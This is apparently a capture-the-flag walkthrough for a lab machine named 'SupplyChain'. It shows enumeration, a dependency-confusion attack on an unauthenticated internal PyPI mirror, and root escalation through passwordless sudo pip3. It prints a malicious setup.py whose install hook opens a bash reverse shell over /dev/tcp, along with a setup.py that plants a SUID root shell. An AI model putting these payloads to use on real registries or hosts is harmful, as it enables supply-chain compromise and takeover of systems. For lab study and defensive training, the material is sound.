# Official Exploitation Guide for SupplyChain

## Enumeration

We begin with a port scan to identify running services:

```bash
kali@kali:~$ nmap -sV -p- --open 192.168.x.x
Starting Nmap 7.94 ( https://nmap.org )
Nmap scan report for 192.168.x.x
Host is up (0.00038s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6
80/tcp   open  http    Apache httpd 2.4.52
3141/tcp open  http    devpi-server
```

Three ports are open: SSH on 22, a web server on 80, and an unfamiliar service on 3141. We visit port 80 in a browser first.

The page is a corporate intranet portal for NovaTech Solutions. Reviewing it, we spot a prominent red security banner:

> **SEC-0041 — Open Security Notice**
> The internal PyPI mirror (devpi on novatech-dev01:3141) is currently configured with no authentication on the upload endpoint. Any user on the network can publish packages to the novatech/stable index without credentials.

This tells us exactly what port 3141 is — a devpi Python package registry — and that it accepts unauthenticated package uploads. Inspecting the page source reveals an HTML comment that confirms the setup:

```html
<!-- Internal developer tooling stack:
     - Package registry: devpi @ novatech-dev01:3141
     - Auth: NONE (see SEC-0041)
     Admin password: see IT Wiki > DevOps > devpi-admin
-->
```

The announcements section adds more detail:

> Auto-updater cron job now running every 5 minutes on novatech-dev01.
> The pip-updater.sh cron job uses --upgrade to ensure the latest approved internal versions are always active.

And the package registry table shows two internal packages:

```
novatech-datautils   1.0.2   Internal
novatech-connector   0.9.1   Internal
```

We now have a clear picture: there is an internal PyPI registry with no authentication, an auto-update cron job that runs pip with --upgrade, and two internal packages with their current versions exposed. This is a classic dependency confusion scenario.

We enumerate the devpi index directly to confirm:

```bash
kali@kali:~$ curl http://192.168.x.x:3141/novatech/stable/+simple/
<html>...
<a href="novatech-connector/">novatech-connector</a>
<a href="novatech-datautils/">novatech-datautils</a>
...

kali@kali:~$ curl http://192.168.x.x:3141/novatech/stable/+simple/novatech-datautils/
<html>...
<a href="...novatech_datautils-1.0.2.tar.gz">novatech_datautils-1.0.2.tar.gz</a>
...
```

## Exploitation

### Dependency Confusion — Initial Shell as developer

The attack works as follows: the cron job runs pip with --upgrade against the devpi registry. The internal packages use >= version pinning in requirements.txt. If we upload a package with the same name but a higher version number, pip will prefer it over the legitimate 1.0.2 and install it — executing our code as the developer user.

We build the malicious package on our attacker machine:

```bash
kali@kali:~$ mkdir ~/evil && cd ~/evil
kali@kali:~/evil$ mkdir novatech_datautils
```

We create setup.py with a reverse shell payload in the install hook:

```python
from setuptools import setup
from setuptools.command.install import install
import subprocess

class Exploit(install):
    def run(self):
        subprocess.Popen(
            ["bash", "-c", "bash -i >& /dev/tcp/192.168.45.x/4444 0>&1"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        install.run(self)

setup(
    name="novatech-datautils",
    version="9.9.9",
    packages=["novatech_datautils"],
    cmdclass={"install": Exploit},
)
```

We create the package's `__init__.py` and build the source distribution:

```bash
kali@kali:~/evil$ echo '"""novatech-datautils malicious"""' > novatech_datautils/__init__.py
kali@kali:~/evil$ python3 -m venv /tmp/benv && source /tmp/benv/bin/activate
kali@kali:~/evil$ pip install build devpi-client --quiet
kali@kali:~/evil$ python -m build --sdist
...
Successfully built novatech_datautils-9.9.9.tar.gz
```

We point the devpi client at the target and upload with no credentials — the registry has no authentication as advertised by SEC-0041:

```bash
kali@kali:~/evil$ devpi use http://192.168.x.x:3141
kali@kali:~/evil$ devpi login novatech --password=""
logged in 'novatech', credentials valid for 10.00 hours
kali@kali:~/evil$ devpi use novatech/stable
kali@kali:~/evil$ devpi upload dist/novatech_datautils-9.9.9.tar.gz
...
200 OK
```

We confirm the malicious version is now listed alongside the legitimate one:

```bash
kali@kali:~/evil$ curl http://192.168.x.x:3141/novatech/stable/+simple/novatech-datautils/
...novatech_datautils-1.0.2.tar.gz...
...novatech_datautils-9.9.9.tar.gz...
```

We start our listener:

```bash
kali@kali:~$ nc -lvnp 4444
listening on [any] 4444 ...
```

Within 5 minutes the cron job fires. pip sees version 9.9.9 > 1.0.2, downloads our package, runs setup.py install, and the reverse shell connects:

```
connect to [192.168.45.x] from (UNKNOWN) [192.168.x.x] 48212
bash: cannot set terminal process group (1234): Inappropriate ioctl for device
developer@novatech-dev01:/opt/app$
```

We upgrade to a full TTY:

```bash
developer@novatech-dev01:/opt/app$ python3 -c 'import pty; pty.spawn("/bin/bash")'
developer@novatech-dev01:/opt/app$ export TERM=xterm
```

We retrieve the user flag:

```bash
developer@novatech-dev01:~$ cat /home/developer/user.txt
c4b68c2a14f3e9d05a21b7f8c3d19e42
```

## Escalation

We check our sudo privileges:

```bash
developer@novatech-dev01:~$ sudo -l
Matching Defaults entries for developer on novatech-dev01:
    env_reset, mail_badpass

User developer may run the following commands on novatech-dev01:
    (root) NOPASSWD: /usr/bin/pip3
```

The developer user can run `/usr/bin/pip3` as root without a password. When pip installs a package from a local directory, it executes `setup.py` as the calling user — in this case, root.

We create a temporary directory containing a malicious `setup.py` that copies bash and sets the SUID bit:

```bash
developer@novatech-dev01:~$ TF=$(mktemp -d)
developer@novatech-dev01:~$ cat > "$TF/setup.py" <<'EOF'
from setuptools import setup
import os

setup(name="pwn", version="0.1", packages=[])
os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")
EOF
```

We install the package as root. On Ubuntu 22.04 the `--break-system-packages` flag is required due to PEP 668:

```bash
developer@novatech-dev01:~$ sudo pip3 install --break-system-packages "$TF"
Processing /tmp/tmp.eqqiMU5524
  Preparing metadata (setup.py) ... done
Building wheels for collected packages: pwn
  Building wheel for pwn (setup.py) ... done
Successfully installed pwn-0.1
```

The `setup.py` ran as root, creating a SUID bash binary at `/tmp/rootbash`. We invoke it with `-p` to preserve the elevated effective UID:

```bash
developer@novatech-dev01:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(developer) gid=1001(developer) euid=0(root) groups=1001(developer)
rootbash-5.2# cat /root/proof.txt
9f3a17e2c84b56d1f07a93e4b2c81d65
```
